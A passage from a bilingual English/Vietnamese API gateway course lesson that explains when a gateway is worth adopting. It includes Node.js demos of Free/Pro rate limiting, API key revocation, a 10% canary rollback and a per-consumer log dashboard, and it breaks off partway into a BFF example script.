<li>Create a <code>NOTES.md</code> file in your ongoing project folder and write your first <strong>two-sentence chapter reflection</strong> for Section 0 (Sentence 1: what problem an API Gateway solves and when it is NOT needed; Sentence 2: what breaks if it is misconfigured or added prematurely).</li>
</ol>
<p><strong>Done when:</strong> both Node scripts exit with code 0, your edited <code>01-free-pro-and-canary.mjs</code> prints <code>quotes-v2=4</code> at 20% canary plus a new dashboard row for <code>team-lab</code>, <code>02-bff-vs-chatty-mobile.mjs</code> includes <code>latestNotification</code> without leaking internal fields, and <code>NOTES.md</code> contains your two sentences.</p></div>

<h3>🗂 Key terms</h3>
<div class="kv-grid">
  <div class="kv"><span class="k">Monolith</span><span class="v">A single unified backend process where all features live in one codebase and deploy together — usually served fine by plain Nginx without an API Gateway.</span></div>
  <div class="kv"><span class="k">Microservices</span><span class="v">An architecture splitting a backend into multiple independently deployed services (possibly in different languages like Node.js and Spring Boot).</span></div>
  <div class="kv"><span class="k">Backend-for-Frontend (BFF)</span><span class="v">An endpoint or thin service tailored to one client type (e.g., mobile) that aggregates parallel upstream calls and trims JSON payloads.</span></div>
  <div class="kv"><span class="k">Canary release</span><span class="v">Gradually shifting a small percentage of live traffic (such as 10%) to a new service version to verify stability before full rollout.</span></div>
  <div class="kv"><span class="k">Rollback</span><span class="v">Immediately reverting traffic back to the previous stable version (setting v2 weight to 0%) when error rates or latency breach limits.</span></div>
  <div class="kv"><span class="k">Tiered quota (Free / Pro)</span><span class="v">Assigning different request rate limits per API consumer plan and enforcing them uniformly at the gateway with HTTP <code>429</code>.</span></div>
  <div class="kv"><span class="k">Blast radius</span><span class="v">How much of a system goes down when a single component or configuration fails — very large at an API Gateway because all traffic enters there.</span></div>
</div>

<h3>📌 Summary</h3>
<ul>
  <li>Skip an API Gateway for a single small monolith (just like cuongthai.com keeps plain Nginx in front of its single Express backend today); adopt one when you have multiple services, multiple client shapes or tiered public API plans.</li>
  <li>Across nine chapters you will build five concrete patterns: a polyglot Node.js + Spring Boot JWT front door, a Free/Pro rate-limited API, a 3-service mobile BFF, a 10% canary with instant rollback, and a per-consumer latency/5xx/429 dashboard.</li>
  <li>Live Node simulations proved that per-plan quotas, instant key revocation, 10% canary rollback and BFF payload trimming all work cleanly at the edge without polluting backend business code.</li>
  <li>A gateway reduces duplicated security code across services, but increases config blast radius — so configs belong in Git, pass staging smoke tests, and never expose Admin API to the Internet.</li>
  <li>Follow the four study rules: go in chapter order, type every command and predict output first, write two sentences after each chapter, and grow one ongoing project repo from Chapter 1 to Capstone 9.2.</li>
  <li>Review API Design, Nginx, Authentication and Docker first; pair this course with System Design, Redis and Observability, then continue into Kubernetes.</li>
</ul>

<a class="link-card" href="https://developer.konghq.com/gateway/" target="_blank" rel="noopener">
  <span class="lc-ico">🦍</span>
  <span class="lc-body"><span class="lc-title">Kong Gateway Documentation</span><span class="lc-sub">Official guide to Kong services, routes, upstreams, consumers and plugins (remember to distinguish OSS <code>kong:3.9</code> from paid enterprise plugins).</span></span>
</a>
<a class="link-card" href="https://developer.konghq.com/gateway/db-less-mode/" target="_blank" rel="noopener">
  <span class="lc-ico">📄</span>
  <span class="lc-body"><span class="lc-title">Kong DB-less &amp; Declarative Configuration</span><span class="lc-sub">How to declare upstreams, weighted canary targets, consumers and plugins in one Git-versioned <code>kong.yml</code>.</span></span>
</a>
<a class="link-card" href="https://microservices.io/patterns/apigateway.html" target="_blank" rel="noopener">
  <span class="lc-ico">🏛️</span>
  <span class="lc-body"><span class="lc-title">Microservices.io — API Gateway &amp; Backends for Frontends</span><span class="lc-sub">Trade-offs of introducing an API Gateway and BFF layer, including when the pattern adds unnecessary complexity.</span></span>
</a>
<a class="link-card" href="https://datatracker.ietf.org/doc/html/rfc6585" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">IETF RFC 6585 — 429 Too Many Requests</span><span class="lc-sub">Official HTTP standard for throttling Free/Pro API consumers cleanly alongside the <code>Retry-After</code> header.</span></span>
</a>
<a class="link-card" href="https://api-security.owasp.org/editions/2023/en/0x11-t10" target="_blank" rel="noopener">
  <span class="lc-ico">🛡️</span>
  <span class="lc-body"><span class="lc-title">OWASP API Security Top 10 (2023)</span><span class="lc-sub">Top real-world API failure modes — including unrestricted resource consumption and broken authentication — mitigated at the gateway.</span></span>
</a>
<a class="link-card" href="https://engineering.fb.com/2021/10/05/networking-traffic/outage-details/" target="_blank" rel="noopener">
  <span class="lc-ico">🚨</span>
  <span class="lc-body"><span class="lc-title">Meta Engineering — October 4, 2021 Outage Details</span><span class="lc-sub">Official postmortem illustrating how a single unchecked edge/network config change can isolate healthy backend systems.</span></span>
</a>
<p class="note-ct"><strong>Next lesson:</strong> <a href="/courses/api-gateway/learn?lessonSlug=api-gateway-0-1-so-sanh">0.1 — Gateway vs reverse proxy vs load balancer vs service mesh</a> — put all four side by side so you never confuse them in code or interviews.</p>
</div>
<div class="ml-vi">
<span class="eyebrow">Mục 0 · Bắt đầu tại đây (2/2) · Quyết định &amp; cách học</span>
<h2>Đừng lắp API Gateway chỉ vì nghe hay: bảng kiểm khi nào cần, 5 bài toán thực chiến và cách học để nhớ lâu</h2>
<p class="lead">Ở <a href="/courses/api-gateway/learn?lessonSlug=api-gateway-0-8-bat-dau-tai-day">Bắt đầu tại đây (1/2)</a>, bạn đã hiểu API Gateway là quầy lễ tân của backend và tự tay chạy thử một gateway mini chia đường, kiểm vé và chặn quá tải. Trước khi mở Docker cài Kong, có một phản xạ kỹ sư còn quý hơn: biết <strong>khi nào API Gateway thật sự giải quyết nỗi đau, và khi nào lắp vào chỉ tổ rước thêm việc</strong>. Bài mở đầu thứ hai này đưa cho bạn bảng kiểm quyết định rõ ràng (monolith với nhiều service), giới thiệu 5 bài toán thực chiến bạn sẽ tự tay dựng suốt khoá — kèm hai bản chạy thử thật bằng Node.js và cấu hình Kong 3.9 tương đương — rồi chốt cách học và nhịp tuần để học xong là làm được ngay.</p>

<h3>Khi nào thật sự CẦN API Gateway — và khi nào KHÔNG</h3>
<p>Hãy tưởng tượng một tiệm tạp hoá gia đình chỉ có một gian nhà và một quầy thu ngân. Bạn có đi thuê hẳn đội lễ tân mặc vest, lắp cửa xoay quét thẻ từ và dựng bảng chỉ tầng 10 lầu trước cửa tiệm không? Chắc chắn không: bạn tốn thêm tiền vận hành, khách mua chai nước phải chờ qua thêm một chốt, và lỡ cửa xoay kẹt là cả tiệm phải đóng cửa. Ngược lại, với một toà nhà văn phòng 5 công ty vừa đón khách lẻ, vừa đón hội viên VIP, vừa đón shipper giao hàng — thiếu quầy lễ tân chung thì công ty nào cũng phải tự thuê bảo vệ riêng, sảnh tắc cứng và mạnh ai nấy làm.</p>
<p>Hệ thống backend ngoài đời cũng y hệt vậy. API Gateway mang lại một chặng mạng thêm, thêm một máy chủ/container phải theo dõi và cập nhật, và thêm một điểm mà cấu hình sai là ảnh hưởng toàn hệ. <strong>Bạn chỉ nên trả cái giá đó khi dự án chạm ít nhất một trong ba ngưỡng rõ ràng sau</strong>:</p>

<table>
  <thead>
    <tr><th>Hệ thống của bạn hiện tại</th><th>Có cần API Gateway riêng?</th><th>Vì sao</th><th>Lựa chọn hợp lý hơn lúc này</th></tr>
  </thead>
  <tbody>
    <tr><td><strong>Một monolith (ứng dụng nguyên khối)</strong> — 1 app Express hoặc Spring Boot phục vụ 1 trang web</td><td><strong>Không</strong></td><td>Xác thực, rate limit và CORS đã nằm gọn trong 1 kho mã; gắn thêm Kong chỉ thêm chặng mạng và thêm container nuôi tốn RAM mà không giải được nỗi đau chia đường nào.</td><td>Nginx thuần (HTTPS + proxy ngược) + middleware ngay trong Express/Spring.</td></tr>
    <tr><td><strong>Nhóm nhỏ (1–3 người)</strong> làm MVP hoặc đồ án CRUD dùng chung 1 cơ sở dữ liệu</td><td><strong>Không</strong></td><td>Tách microservice quá sớm làm chậm tiến độ; lắp gateway không sửa được chuyện thiết kế nghiệp vụ chưa rõ.</td><td>Modular monolith (nguyên khối chia module gọn) sau Nginx thuần.</td></tr>
    <tr><td><strong>Có nhiều service độc lập</strong> (vd: service phòng lab bằng Node.js + đặt lịch bằng Spring Boot + thông báo)</td><td><strong>Cần</strong></td><td>Client chỉ nhớ một địa chỉ; kiểm JWT, CORS, log và chia đường không phải viết lặp lại bằng nhiều ngôn ngữ khác nhau.</td><td>Kong OSS (<code>kong:3.9</code>), Spring Cloud Gateway hoặc AWS API Gateway.</td></tr>
    <tr><td><strong>Có nhiều loại client</strong> (web trình duyệt, app điện thoại iOS/Android, đối tác gọi API)</td><td><strong>Cần</strong></td><td>Web cần CORS và dữ liệu đầy đủ; điện thoại cần endpoint BFF gọn nhẹ ít lượt gọi; đối tác cần API key và hạn mức riêng.</td><td>API Gateway + tầng BFF mỏng phục vụ từng nhóm client.</td></tr>
    <tr><td><strong>Bán hoặc mở API công khai</strong> có gói Free / Pro và hạn mức lượt gọi</td><td><strong>Cần</strong></td><td>Cần cấp API key theo từng khách hàng (consumer), chặn vượt hạn mức (<code>429</code> + <code>Retry-After</code>), thu hồi khoá lộ trong vài giây và thống kê lượt dùng.</td><td>Kong OSS / AWS API Gateway / Apigee tuỳ quy mô.</td></tr>
  </tbody>
</table>

<div class="lz-flow">
  <div class="lz-step"><span class="lz-k">Kiểm tra 1</span><span class="lz-t">Có bao nhiêu service?</span><span class="lz-d">Chỉ có 1 tiến trình Express hoặc Spring Boot duy nhất? Đừng vội cài Kong — xét tiếp hai câu sau đã.</span></div>
  <div class="lz-step"><span class="lz-k">Kiểm tra 2</span><span class="lz-t">Có nhiều loại client?</span><span class="lz-d">Web, app điện thoại và đối tác có cần luật CORS, xác thực hoặc endpoint BFF gộp dữ liệu khác nhau không?</span></div>
  <div class="lz-step"><span class="lz-k">Kiểm tra 3</span><span class="lz-t">Có bán API theo gói?</span><span class="lz-d">Bạn có cần cấp API key, chia hạn mức Free/Pro, thu hồi khoá lộ ngay và đo số 429 theo từng khách không?</span></div>
  <div class="lz-step"><span class="lz-k">Chốt chọn</span><span class="lz-t">Bỏ qua hay dùng</span><span class="lz-d">Cả 3 đều "Không" ⇒ giữ Nginx thuần. Có từ 1 câu "Có" trở lên ⇒ API Gateway bắt đầu đáng đồng tiền.</span></div>
</div>

<div class="note-ct"><p><strong>Nhìn thẳng vào thực tế vận hành của chính cuongthai.com:</strong> phần web chính của cuongthai.com đang chạy <code>Cloudflare → nginx → Docker Compose</code> trên một VPS 6 GB RAM với duy nhất một backend Express + TypeScript và frontend Next.js. Vì web chỉ có một backend, <strong>giữ Nginx thuần ở cửa là lựa chọn tỉnh táo</strong> — nhét thêm Kong lúc này sẽ tốn thêm RAM trên con VPS 6 GB mà chưa có nhiều service để hưởng lợi. Ngay cả cổng Nginx đơn giản cũng đã dạy những bài học vận hành rất thật: ngày <strong>02/07/2026</strong>, một bản build cũ dựng dở không gắn route <code>/api/v1/gifs</code> gây lỗi <code>404</code> (từ đó mới thêm cửa kiểm smoke-test tự gọi các route GET sau mỗi lần deploy); ngày <strong>18/08/2026</strong>, dựng nhầm Dockerfile nền Alpine/musl cho Prisma bản glibc khiến backend khởi động lại vô tận và cổng trước trả <strong>502 khoảng bảy phút</strong>; ngoài ra <strong>Cloudflare cắt mọi request chờ quá khoảng 100–125 giây bằng mã 524</strong>. Ngược lại, ở mảng tính năng AI nội bộ, cuongthai.com <em>đang</em> áp đúng tư duy gateway: mọi lời gọi LLM đi qua một cổng duy nhất phân tuyến theo loại việc, có chuỗi dự phòng kèm cầu dao khi gặp 401/403 (nghỉ 10 phút, cứ 30 giây dò lại một lượt) và giới hạn chống spam theo phút/ngày.</p></div>

<div class="callout ok"><p>↪ Đã học ở <a href="/courses/docker/learn?lessonSlug=dk-15-4-kubernetes">Docker 15.4 (Từ Compose tới Kubernetes — và khi nào bạn KHÔNG cần nó)</a> và <a href="/courses/nginx/learn?lessonSlug=nginx-3-1-proxy-pass">Nginx 3.1 (proxy_pass)</a>: kỹ sư giỏi biết từ chối tầng hạ tầng chưa cần thiết. Khoá này giữ nguyên tư duy đó cho API Gateway — không thần thánh hoá nó, mà đi thẳng vào đúng những bài toán thật nơi gateway toả sáng.</p></div>

<div class="pitfall co-tieu-de"><p><strong>Bẫy — "Resume-Driven Development" (làm theo CV): gắn Kong đứng trước một monolith CRUD nhỏ chỉ để ghi thêm dòng vào CV.</strong> Trong buổi phỏng vấn thực tập hay fresher, hễ bạn vẽ Kong lên sơ đồ, người hỏi sẽ hỏi ngay: <em>"Dự án của em chỉ có một server Node.js, em thêm Kong để làm gì?"</em> Trả lời "tại công ty lớn hay dùng" sẽ bị trừ điểm vì thiếu tư duy đánh đổi. Ngược lại, nói rõ "với 1 monolith em dùng Nginx thuần, em chỉ đưa Kong vào khi tách sang Node.js + Spring Boot và cần chia gói hạn mức" lại ghi điểm rất mạnh.</p></div>

<h3>Năm bài toán thực chiến bạn sẽ tự tay dựng suốt khoá</h3>
<p>Khoá học không dạy lý thuyết treo lơ lửng. Từ Chương 1 tới Chương 9, mọi bài lab đều xoay quanh năm bài toán có thật mà bạn rất dễ gặp trong đồ án nhóm, kỳ thực tập ở công ty outsourcing hay vòng phỏng vấn System Design:</p>

<div class="lz-stack">
  <div class="lz-layer"><span class="lz-k">1. Một cổng, hai ngôn ngữ (Ch 1–2)</span><span class="lz-v"><strong>Một gateway Kong đứng trước service Node.js và service Spring Boot, kiểm JWT ngay ở gateway.</strong> Client chỉ gọi một địa chỉ; Kong kiểm chữ ký JWT một lần ở cửa (và kiểm hạn token khi bạn bật <code>config.claims_to_verify: [exp]</code>, vì mặc định plugin <code>jwt</code> không tự kiểm <code>exp</code>), xoá các header danh tính tự đặt như <code>X-User-Id</code> bằng <code>request-transformer</code> hoặc <code>pre-function</code> rồi chuyển danh tính sạch xuống cả hai service (<a href="/courses/api-gateway/learn?lessonSlug=api-gateway-1-4-lab-1">Lab 1.4</a> &amp; <a href="/courses/api-gateway/learn?lessonSlug=api-gateway-2-2-jwt">Bài 2.2</a>).</span></div>
  <div class="lz-layer"><span class="lz-k">2. API công khai Free &amp; Pro (Ch 2–3)</span><span class="lz-v"><strong>Một API thời tiết / trích dẫn công khai có gói Free và Pro (API key + giới hạn lượt gọi theo gói).</strong> Mỗi khách hàng có khoá riêng và trần lượt gọi riêng; gọi quá hạn mức nhận <code>429 Too Many Requests</code> kèm <code>Retry-After</code>; lộ khoá nào khoá ngay đúng khoá đó ở cửa (<a href="/courses/api-gateway/learn?lessonSlug=api-gateway-2-1-key-auth">2.1</a> &amp; <a href="/courses/api-gateway/learn?lessonSlug=api-gateway-3-3-quota-goi">3.3</a>).</span></div>
  <div class="lz-layer"><span class="lz-k">3. BFF cho điện thoại (Ch 4)</span><span class="lz-v"><strong>Backend-for-Frontend (BFF — backend riêng cho từng loại giao diện): một endpoint cho một màn hình điện thoại gộp dữ liệu từ ba service.</strong> Giảm từ 3 lượt gọi mạng di động xuống 1 lượt, gọi song song 3 service nội bộ và cắt sạch trường thừa/nội bộ (<a href="/courses/api-gateway/learn?lessonSlug=api-gateway-4-4-bff-gop">Bài 4.4</a>).</span></div>
  <div class="lz-layer"><span class="lz-k">4. Canary 10% &amp; quay lui (Ch 6)</span><span class="lz-v"><strong>Triển khai canary (phát hành thử từng phần): chuyển 10% lưu lượng sang bản v2 của một service và quay lui ngay từ gateway.</strong> Thử nghiệm v2 trên lưu lượng thật mà không đánh cược 100% người dùng; thấy v2 nổ lỗi 5xx là kéo trọng số về 0% ngay tại cổng (<a href="/courses/api-gateway/learn?lessonSlug=api-gateway-6-2-canary">Bài 6.2</a>).</span></div>
  <div class="lz-layer"><span class="lz-k">5. Dashboard theo consumer (Ch 5)</span><span class="lz-v"><strong>Dashboard độ trễ, tỉ lệ lỗi và số 429 theo từng consumer, lấy từ log của gateway.</strong> Vì mọi request đều đi qua cửa vào, bạn soi được ngay ai đang gọi quá tải và service nào đang chậm (<a href="/courses/api-gateway/learn?lessonSlug=api-gateway-5-1-log">5.1</a> &amp; <a href="/courses/api-gateway/learn?lessonSlug=api-gateway-5-2-metrics">5.2</a>).</span></div>
</div>

<div class="callout ok"><p>↪ Đã học ở <a href="/courses/authentication/learn?lessonSlug=auth-4-7-lab-kiem-jwt">Authentication Lab 4 (Bộ xác minh JWT)</a>, <a href="/courses/api-design/learn?lessonSlug=api-5-3-rate-limit">API Design 5.3 (Giới hạn tần suất)</a> và <a href="/courses/log-tu-a-den-z/learn?lessonSlug=log-10-2-nginx-access-error">Log từ A–Z 10.2 (Đọc access/error log Nginx)</a>: cách tự kiểm JWT trong app, toán học của xô token và cấu trúc từng trường log. Khoá này không giảng lại phần gốc đó mà tập trung đặt tất cả lên <strong>tầng gateway dùng chung</strong> cho nhiều service.</p></div>

<h3>Chạy thử từng bước — Gói Free/Pro, Canary 10%, BFF gộp 3 service và bản Kong 3.9 tương đương</h3>
<p>Trước khi chạy Kong bằng Docker ở Bài 0.2, hãy tự tay nhìn tận mắt các bài toán số 2, 3, 4 và 5 hoạt động qua HTTP thật ngay trên máy bạn. Ta vẫn tách bạch hai lớp: <strong>Lớp 1</strong> chạy thật bằng Node.js thuần (không cần cài gói ngoài, output chép từ lần chạy thật); <strong>Lớp 2</strong> là tệp khai báo <code>kong.yml</code> chuẩn bản mã nguồn mở <code>kong:3.9</code> và lệnh <code>curl</code> để bạn tự chạy trên máy có Docker.</p>

<p><strong>Demo 1 — API gói Free/Pro + thu hồi khoá lộ + canary 10% quay lui + dashboard mini từ log gateway.</strong> Tạo tệp <code>chay/api-gateway-0-9-bat-dau-khi-nao-can/01-free-pro-and-canary.mjs</code>. Hai cổng <code>21411</code> và <code>21412</code> đóng vai bản <code>quotes-v1</code> và <code>quotes-v2</code> đứng sau một gateway ở cổng <code>21410</code>:</p>

<pre><code class="language-javascript"><span class="tok-comment">// chay/api-gateway-0-9-bat-dau-khi-nao-can/01-free-pro-and-canary.mjs</span>
<span class="tok-comment">// Chay voi Node 22+: node chay/api-gateway-0-9-bat-dau-khi-nao-can/01-free-pro-and-canary.mjs</span>
import http from 'node:http';

const PORT_GW = 21410;
const PORT_V1 = 21411;
const PORT_V2 = 21412;
const WINDOW_MS = 60_000; <span class="tok-comment">// cua so dem 60 giay (1 phut)</span>

<span class="tok-comment">// 1. Hai phien ban cua dich vu trich dan (v1 on dinh, v2 dang thu canary)</span>
let v2Broken = false;
const quoteV1 = http.createServer((req, res) =&gt; {
  res.writeHead(200, { 'Content-Type': 'application/json' });
  res.end(JSON.stringify({
    version: 'v1',
    quote: 'Start simple; add a gateway when the pain is real.',
  }));
});

const quoteV2 = http.createServer((req, res) =&gt; {
  if (v2Broken) {
    res.writeHead(500, { 'Content-Type': 'application/json' });
    res.end(JSON.stringify({ version: 'v2', error: 'NullPointerException in quote formatter' }));
    return;
  }
  res.writeHead(200, { 'Content-Type': 'application/json' });
  res.end(JSON.stringify({
    version: 'v2',
    quote: 'Start simple; add a gateway when the pain is real.',
    tags: ['architecture', 'gateway'],
  }));
});

<span class="tok-comment">// 2. Bang goi API (Free vs Pro) va trang thai canary + log gateway</span>
const CONSUMERS = new Map([
  ['key-free-01', { id: 'free-student', plan: 'free', limitPerMin: 2, active: true }],
  ['key-pro-01', { id: 'pro-partner', plan: 'pro', limitPerMin: 30, active: true }],
]);
const counters = new Map(); <span class="tok-comment">// consumerId -&gt; { count, windowStart }</span>
const accessLogs = []; <span class="tok-comment">// mo phong log truy cap tai gateway de dung dashboard</span>

let canaryPercent = 0; <span class="tok-comment">// % luu luong sang v2 (0 = tat, 10 = 10% canary)</span>
let canaryCursor = 0;

function pickUpstream() {
  if (canaryPercent &lt;= 0) return { name: 'quotes-v1', url: &#96;http://127.0.0.1:&#36;{PORT_V1}&#96; };
  canaryCursor++;
  <span class="tok-comment">// Chia trong so chinh xac: 10% -&gt; moi 10 request co 1 request sang v2</span>
  const hitV2 = (canaryCursor % Math.round(100 / canaryPercent)) === 0;
  return hitV2
    ? { name: 'quotes-v2', url: &#96;http://127.0.0.1:&#36;{PORT_V2}&#96; }
    : { name: 'quotes-v1', url: &#96;http://127.0.0.1:&#36;{PORT_V1}&#96; };
}

const gateway = http.createServer(async (req, res) =&gt; {
  const started = performance.now();
  const apiKey = req.headers['x-api-key'];
  const consumer = typeof apiKey === 'string' ? CONSUMERS.get(apiKey) : null;

  <span class="tok-comment">// Buoc 1: Kiem tra API key + trang thai thu hoi</span>
  if (!consumer || !consumer.active) {
    const ms = Number((performance.now() - started).toFixed(2));
    accessLogs.push({ consumer: consumer ? consumer.id : 'anonymous', status: 401, upstream: 'none', ms });
    res.writeHead(401, { 'Content-Type': 'application/json' });
    res.end(JSON.stringify({ error: consumer ? 'API key revoked' : 'Invalid API key' }));
    return;
  }

  <span class="tok-comment">// Buoc 2: Gioi han luot goi theo goi trong cua so 60 giay (Free = 2/phut, Pro = 30/phut)</span>
  const now = Date.now();
  let bucket = counters.get(consumer.id);
  if (!bucket || now - bucket.windowStart &gt;= WINDOW_MS) {
    bucket = { count: 0, windowStart: now };
    counters.set(consumer.id, bucket);
  }
  if (bucket.count &gt;= consumer.limitPerMin) {
    const ms = Number((performance.now() - started).toFixed(2));
    const retryAfter = Math.max(1, Math.ceil((bucket.windowStart + WINDOW_MS - now) / 1000));
    accessLogs.push({ consumer: consumer.id, status: 429, upstream: 'none', ms });
    res.writeHead(429, {
      'Content-Type': 'application/json',
      'X-Plan': consumer.plan,
      'RateLimit-Limit': String(consumer.limitPerMin),
      'RateLimit-Remaining': '0',
      'Retry-After': String(retryAfter),
    });
    res.end(JSON.stringify({ error: 'Quota exceeded for plan ' + consumer.plan }));
    return;
  }
  bucket.count++;
  const remaining = consumer.limitPerMin - bucket.count;

  <span class="tok-comment">// Buoc 3: Chia luu luong canary v1/v2</span>
  const target = pickUpstream();
  const upstreamRes = await fetch(&#96;&#36;{target.url}&#36;{req.url}&#96;);
  const body = await upstreamRes.text();
  const ms = Number((performance.now() - started).toFixed(2));

  accessLogs.push({ consumer: consumer.id, status: upstreamRes.status, upstream: target.name, ms });
  res.writeHead(upstreamRes.status, {
    'Content-Type': 'application/json',
    'X-Plan': consumer.plan,
    'X-Upstream': target.name,
    'RateLimit-Limit': String(consumer.limitPerMin),
    'RateLimit-Remaining': String(remaining),
  });
  res.end(body);
});

const listen = (srv, port) =&gt; new Promise((ok) =&gt; srv.listen(port, '127.0.0.1', ok));
const close = (srv) =&gt; new Promise((ok) =&gt; srv.close(ok));
const guard = setTimeout(() =&gt; { console.error('Timeout guard'); process.exit(1); }, 15_000);
guard.unref();

async function hit(label, key) {
  const r = await fetch(&#96;http://127.0.0.1:&#36;{PORT_GW}/api/v1/quote&#96;, {
    headers: { 'x-api-key': key },
  });
  const plan = r.headers.get('x-plan') ?? '-';
  const up = r.headers.get('x-upstream') ?? 'gateway';
  const rem = r.headers.get('ratelimit-remaining') ?? '-';
  const retry = r.headers.get('retry-after');
  const tail = retry ? &#96;, Retry-After=&#36;{retry}s&#96; : '';
  console.log(&#96;&#36;{label} =&gt; HTTP &#36;{r.status} [plan=&#36;{plan}, upstream=&#36;{up}, rem=&#36;{rem}&#36;{tail}]&#96;);
  return { status: r.status, upstream: up };
}

try {
  await Promise.all([listen(quoteV1, PORT_V1), listen(quoteV2, PORT_V2), listen(gateway, PORT_GW)]);

  console.log('=== 1. Goi Free (2/phut) vs Pro (30/phut) tren cung 1 gateway ===');
  await hit('FREE #1', 'key-free-01');
  await hit('FREE #2', 'key-free-01');
  await hit('FREE #3', 'key-free-01');
  await hit('PRO  #1', 'key-pro-01');

  console.log('&#92;n=== 2. Lo khoa Free -&gt; thu hoi ngay o gateway (khong sua code service) ===');
  CONSUMERS.get('key-free-01').active = false;
  await hit('FREE revoked', 'key-free-01');

  console.log('&#92;n=== 3. Bat canary 10% sang v2 (20 request cua Pro) ===');
  canaryPercent = 10;
  let cV1 = 0, cV2 = 0;
  for (let i = 1; i &lt;= 20; i++) {
    const r = await fetch(&#96;http://127.0.0.1:&#36;{PORT_GW}/api/v1/quote&#96;, {
      headers: { 'x-api-key': 'key-pro-01' },
    });
    if (r.headers.get('x-upstream') === 'quotes-v2') cV2++; else cV1++;
  }
  console.log(&#96;Canary 10% result (20 req): quotes-v1=&#36;{cV1}, quotes-v2=&#36;{cV2}&#96;);

  console.log('&#92;n=== 4. Ban v2 bat dau loi 500 -&gt; chu dong dat canary ve 0% (thao tac tay/CI) ===');
  v2Broken = true;
  canaryCursor = 9; <span class="tok-comment">// request tiep theo (thu 10) se cham v2 dang loi</span>
  await hit('Canary hits broken v2', 'key-pro-01');

  canaryPercent = 0; <span class="tok-comment">// chu dong quay lui ve 100% v1 (khong phai tu dong)</span>
  let okAfterRollback = 0;
  for (let i = 0; i &lt; 5; i++) {
    const r = await fetch(&#96;http://127.0.0.1:&#36;{PORT_GW}/api/v1/quote&#96;, {
      headers: { 'x-api-key': 'key-pro-01' },
    });
    if (r.status === 200 &amp;&amp; r.headers.get('x-upstream') === 'quotes-v1') okAfterRollback++;
  }
  console.log(&#96;Sau quay lui (canary=0%): &#36;{okAfterRollback}/5 request ve quotes-v1 thanh cong (HTTP 200)&#96;);

  console.log('&#92;n=== 5. Dashboard mini tong hop tu access log cua gateway ===');
  const byConsumer = new Map();
  for (const row of accessLogs) {
    const g = byConsumer.get(row.consumer) ?? { total: 0, s200: 0, s401: 0, s429: 0, s500: 0, lats: [] };
    g.total++;
    if (row.status === 200) g.s200++;
    else if (row.status === 401) g.s401++;
    else if (row.status === 429) g.s429++;
    else if (row.status &gt;= 500) g.s500++;
    g.lats.push(row.ms);
    byConsumer.set(row.consumer, g);
  }
  for (const [id, g] of byConsumer) {
    const sorted = [...g.lats].sort((a, b) =&gt; a - b);
    const p95 = sorted[Math.min(sorted.length - 1, Math.floor(sorted.length * 0.95))];
    console.log(&#96;consumer=&#36;{id} | total=&#36;{g.total} | 200=&#36;{g.s200} | 401=&#36;{g.s401} | 429=&#36;{g.s429} | 5xx=&#36;{g.s500} | p95=&#36;{p95}ms&#96;);
  }
} finally {
  clearTimeout(guard);
  await Promise.all([close(gateway), close(quoteV1), close(quoteV2)]);
}</code></pre>

<pre><code class="language-bash">node chay/api-gateway-0-9-bat-dau-khi-nao-can/01-free-pro-and-canary.mjs</code></pre>
<div class="out">=== 1. Goi Free (2/phut) vs Pro (30/phut) tren cung 1 gateway ===
FREE #1 =&gt; HTTP 200 [plan=free, upstream=quotes-v1, rem=1]
FREE #2 =&gt; HTTP 200 [plan=free, upstream=quotes-v1, rem=0]
FREE #3 =&gt; HTTP 429 [plan=free, upstream=gateway, rem=0, Retry-After=60s]
PRO  #1 =&gt; HTTP 200 [plan=pro, upstream=quotes-v1, rem=29]

=== 2. Lo khoa Free -&gt; thu hoi ngay o gateway (khong sua code service) ===
FREE revoked =&gt; HTTP 401 [plan=-, upstream=gateway, rem=-]

=== 3. Bat canary 10% sang v2 (20 request cua Pro) ===
Canary 10% result (20 req): quotes-v1=18, quotes-v2=2

=== 4. Ban v2 bat dau loi 500 -&gt; chu dong dat canary ve 0% (thao tac tay/CI) ===
Canary hits broken v2 =&gt; HTTP 500 [plan=pro, upstream=quotes-v2, rem=8]
Sau quay lui (canary=0%): 5/5 request ve quotes-v1 thanh cong (HTTP 200)

=== 5. Dashboard mini tong hop tu access log cua gateway ===
consumer=free-student | total=4 | 200=2 | 401=1 | 429=1 | 5xx=0 | p95=6.24ms
consumer=pro-partner | total=27 | 200=26 | 401=0 | 429=0 | 5xx=1 | p95=1.15ms</div>

<p><em>(Đo thật một lần chạy trên máy soạn: macOS arm64, Node v22.23.3 — độ trễ p95 trên máy bạn sẽ khác.)</em> Hãy để ý bốn việc lớn vừa xảy ra mà <strong>không sửa một dòng code nghiệp vụ nào</strong> trong <code>quoteV1</code>: khách Free bị chặn <code>429</code> ngay lượt 3 trong cửa sổ 60 giây kèm <code>Retry-After=60s</code> tính theo phần cửa sổ còn lại trong khi khách Pro vẫn chạy mượt; khi khoá Free bị lộ, chỉ tắt cờ <code>active</code> ở gateway là trả <code>401</code> tức thì; canary 10% gửi đúng 2/20 request sang <code>quotes-v2</code>, và <strong>sau khi thấy <code>500</code>, ta chủ động đặt canary về <code>0%</code> (thao tác tay/CI — cả script lẫn trọng số upstream của Kong OSS đều không tự quay lui theo tỉ lệ 5xx)</strong>; cuối cùng chính log truy cập của gateway tự vẽ ra bảng tổng hợp <code>200</code>, <code>401</code>, <code>429</code>, <code>5xx</code> và <code>p95</code> theo từng consumer. Ở đây <strong><code>p95</code> = 95% request nhanh hơn hoặc bằng mức này</strong> — lưu ý rằng với chỉ 4 mẫu (như <code>free-student</code>), <code>p95</code> chính là giá trị lớn nhất.</p>

<p><strong>Demo 2 — Backend-for-Frontend (BFF): 1 lượt gọi gọn cho điện thoại so với 3 lượt gọi rời rạc.</strong> Tạo tệp <code>chay/api-gateway-0-9-bat-dau-khi-nao-can/02-bff-vs-chatty-mobile.mjs</code>. Ba service độc lập (<code>labs-node</code>, <code>bookings-spring</code>, <code>notifications-node</code>) giả lập thời gian xử lý 20–30 ms và trả kèm các trường nội bộ mà màn hình điện thoại không hề cần:</p>

<pre><code class="language-javascript"><span class="tok-comment">// chay/api-gateway-0-9-bat-dau-khi-nao-can/02-bff-vs-chatty-mobile.mjs</span>
<span class="tok-comment">// Chay voi Node 22+: node chay/api-gateway-0-9-bat-dau-khi-nao-can/02-bff-vs-chatty-mobile.mjs</span>
import http from 'node:http';

const PORT_BFF = 21415;
const PORT_LABS = 21416;
const PORT_BOOKINGS = 21417;
const PORT_NOTIF = 21418;
const UPSTREAM_TIMEOUT_MS = 120;

const delay = (ms) =&gt; new Promise((r) =&gt; setTimeout(r, ms));
let notifSlow = false;

